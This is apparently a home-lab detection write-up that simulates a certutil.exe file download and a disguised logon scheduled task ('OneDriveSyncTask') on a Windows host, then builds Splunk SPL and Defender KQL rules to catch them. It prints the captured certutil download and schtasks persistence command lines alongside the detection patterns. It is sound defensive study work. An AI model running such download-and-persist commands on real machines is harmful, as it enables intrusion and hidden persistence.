# Day 02: LOLBin Download (`certutil.exe`) & Scheduled Task Persistence

- **Date:** December 21, 2026
- **MITRE ATT&CK:** `T1105` (Ingress Tool Transfer), `T1053.005` (Scheduled Task/Job: Scheduled Task)
- **Lab Setup:** `VC01` (Windows 10 + Sysmon) sending logs to `SIEM01` (Splunk Enterprise, `index=sysmon`)
- **Goal:** Run an attack designed to slip past my Day 1 rules (`Temp` and `CurrentVersion\Run`), trace how built-in Windows tools were abused in Splunk, and write reusable detection rules in **SPL** and **KQL**.

---

## 1. What Happened (Short Summary)

I reverted `VC01` to `VC01_Clean_Base` and ran a local PowerShell attack simulation that avoided `AppData\Local\Temp` and the Registry `Run` key completely:

1. Started a temporary local web server (`http://127.0.0.1:8088/`) serving a harmless batch file (`whoami /groups` and `ipconfig` redirected to `C:\Users\Public\netcheck.log`).
2. Used built-in `certutil.exe` to download the file to `C:\Users\Public\edge_sync.bat`.
3. Used `schtasks.exe` to create a logon Scheduled Task named `OneDriveSyncTask`, then ran it right away.

**Day 1 rule check:** Both of my Day 1 rules returned **0 events** because nothing touched `Temp` or `CurrentVersion\Run`.

---

## 2. What I Found in Splunk

### Stage 1: File Download via `certutil.exe`
- **Search used:** `index=sysmon host="VC01*" "certutil"`
- **EventCodes seen:** `1` and `11` only (**no `EventCode=3`** network log appeared)
- **Process Created (`EventCode=1`):**
  - **User:** `VC01`
  - **Parent (`ParentImage`):** `powershell.exe`
  - **CommandLine:**
    ```text
    "C:\Windows\system32\certutil.exe" -urlcache -split -f [http://127.0.0.1:8088/sync.txt](http://127.0.0.1:8088/sync.txt) C:\Users\Public\edge_sync.bat
    ```
- **File Created (`EventCode=11`):**
  - **Writer (`Image`):** `certutil.exe`
  - **Dropped File (`TargetFilename`):** `C:\Users\Public\edge_sync.bat`

### Stage 2: Persistence via `schtasks.exe`
- **Search used:** `index=sysmon host="VC01*" ("schtasks" OR "OneDriveSyncTask")`
- **Task Creation (`EventCode=1`):**
  ```text
  "C:\Windows\system32\schtasks.exe" /create /tn OneDriveSyncTask /tr "cmd.exe /c C:\Users\Public\edge_sync.bat" /sc ONLOGON /f
  ```
- **Why this is sneaky:** `schtasks.exe` only tells Windows Task Scheduler to register the task. When the task actually ran `cmd.exe /c C:\Users\Public\edge_sync.bat`, its **`ParentImage` was `svchost.exe`**, not `powershell.exe` or `schtasks.exe`.
- **Commands executed under the task:** `whoami.exe` and `ipconfig.exe` running as `VC01`.

![svchost.exe spawning the scheduled task](Images/3.png)

---

## 3. Detection Queries

I avoided hardcoding `edge_sync.bat`, `OneDriveSyncTask`, or `127.0.0.1`, and checked `OriginalFileName` too so renamed copies of `certutil.exe` or `schtasks.exe` still get caught.

### Splunk SPL (Tested on `VC01`)

**Rule 1: Suspicious `certutil.exe` download (`T1105`)**
```spl
index=sysmon EventCode=1 (Image="*\\certutil.exe" OR OriginalFileName="*certutil*") (CommandLine="*urlcache*" OR CommandLine="*verifyctl*" OR CommandLine="*http*")
| table _time, host, User, ParentImage, Image, OriginalFileName, CommandLine
```

![certutil.exe Splunk Rule Results](Images/1.png)

**Rule 2: Scheduled task creation via `schtasks.exe` (`T1053.005`)**
```spl
index=sysmon EventCode=1 (Image="*\\schtasks.exe" OR OriginalFileName="*schtasks*") (CommandLine="*/create*" OR CommandLine="*-create*")
| table _time, host, User, ParentImage, Image, OriginalFileName, CommandLine
```

![schtasks.exe Splunk Rule Results](Images/2.png)

### Microsoft Defender XDR KQL

*(Both detections live in the same `DeviceProcessEvents` table.)*

```kql
// Rule 1: Suspicious certutil.exe download (T1105)
DeviceProcessEvents
| where (FileName =~ "certutil.exe" or ProcessVersionInfoOriginalFileName contains "certutil")
    and (ProcessCommandLine contains "urlcache" or ProcessCommandLine contains "verifyctl" or ProcessCommandLine contains "http")
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessVersionInfoOriginalFileName, ProcessCommandLine

// Rule 2: Scheduled task creation via schtasks.exe (T1053.005)
DeviceProcessEvents
| where (FileName =~ "schtasks.exe" or ProcessVersionInfoOriginalFileName contains "schtasks")
    and (ProcessCommandLine contains "/create" or ProcessCommandLine contains "-create")
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessVersionInfoOriginalFileName, ProcessCommandLine
```

---

## 4. Problems I Faced & What I Learned

### Telemetry Lessons
- **No `EventCode=3` (network event) for `certutil.exe`:** Most Sysmon configs ignore `127.0.0.1` loopback traffic (or limit network logging to cut down noise), so I could not rely on network logs to catch the download. `EventCode=1` and `EventCode=11` caught it on their own.
- **`svchost.exe` breaks the process chain:** When a scheduled task runs, `svchost.exe` spawns the payload instead of `powershell.exe` or `schtasks.exe`. Any hunt looking only for `powershell.exe -> cmd.exe` misses this execution.
- **Renamed binaries and flag styles:** Checking only `Image="*\\certutil.exe"` misses attackers who copy and rename `certutil.exe`, and Windows tools accept both `/` and `-` flags (like `/create` and `-create`).

### SPL Mistakes I Caught
First draft I tested: `index=sysmon ((EventCode=1 (Image="*certutil*") AND (Commandline="*urlcache*" )) OR (EventCode=1 (Image="*schtasks*") AND (Commandline="*create*")))`

| What I Wrote | Why It Broke / Gap | Fix |
| :--- | :--- | :--- |
| `Commandline="*urlcache*"` and `Commandline="*create*"` | Splunk field *values* are case-insensitive, but field *names* are case-sensitive. I used capital `L` in `\| table` (`CommandLine`) and lowercase `l` in the filter, so Splunk returned 0 events. | Use `CommandLine` (capital `C` and `L`). |
| `EventCode=1` inside both `OR` branches | Not broken, just repeated logic and extra parentheses. | Move `EventCode=1` once right after `index=sysmon`. |
| `Image="*certutil*"` and `Commandline="*create*"` | Too broad/narrow: `*certutil*` can match unrelated filenames, `*create*` matches task names like `CreateBackup`, and `Image` alone misses renamed copies or `-verifyctl` downloads. | Use `Image="*\\certutil.exe"` (plus `OriginalFileName`), `*/create*` or `*-create*`, and include `*verifyctl*` / `*http*`. |

### KQL Mistakes I Caught
First draft I wrote: two stacked `\| where` lines in `DeviceProcessEvents` with uppercase `AND`/`OR` and single `=` checks.

| What I Wrote | Why It Broke / Gap | Fix |
| :--- | :--- | :--- |
| Two stacked `\| where` lines (`certutil` then `schtasks`) | Stacked `\| where` filters act like `AND`—requiring one single event to be *both* `certutil.exe` and `schtasks.exe` at once (0 results). | Split into two separate queries. |
| Uppercase `AND` / `OR` | Splunk habit—KQL rejects uppercase boolean operators. | Use lowercase `and` / `or`. |
| `FileName="schtasks.exe"` and `ProcessVersionInfoOriginalFileName="certutil.exe` | Single `=` does not work for filtering in KQL. | Use `==` (case-sensitive) or `=~` (case-insensitive). |
| `ProcessCommandLine contains "urlcache" OR "verifyctl" OR "http"` | KQL requires the column name repeated after each `or`, plus parentheses around the `or` group so `and` doesn't bind tighter than `or`. | Wrap in `(...)` and repeat `ProcessCommandLine contains` (or use `has_any`). |
| Missing `"` on `"certutil.exe` and unclosed `(` on `create` | Typos from typing fast. | Close every quote and parenthesis. |
| Exact `"certutil.exe"` on `OriginalFileName`, bare `"create"`, no `\| project` | Some Windows builds include `.mui` in `OriginalFileName`, `"create"` adds task-name noise, Rule 2 skipped `OriginalFileName` for `schtasks`, and there was no output projection. | Use `contains "certutil"` / `contains "schtasks"`, match `"/create"` or `"-create"`, and end with `\| project`. |

### SPL vs. KQL Quick Habits
- **SPL:** uppercase `AND`/`OR`, single `=`, `EventCode`, `\\` inside quotes, `*` wildcards, `\| table`.
- **KQL:** lowercase `and`/`or`, `==`/`=~`, `ActionType` (no `EventCode`), `@""` for Windows paths, no `*` inside `contains`, `\| project`.


---

## 5. Limits & Next Steps

- **Normal admin noise:** `schtasks /create` is used by legitimate IT scripts and installers, and `-urlcache` alone can match routine certificate checks. On a real network, these rules typically need tuning (for example, pairing `urlcache` with `split`/`http` and filtering known software paths or admin parents).
- **Other download tools:** Attackers can also skip `certutil.exe` and use `bitsadmin.exe` or PowerShell `Invoke-WebRequest` instead.
- **Sigma YAML:** I will convert these verified SPL/KQL rules into Sigma YAML once I am more fluent writing both query languages from scratch.
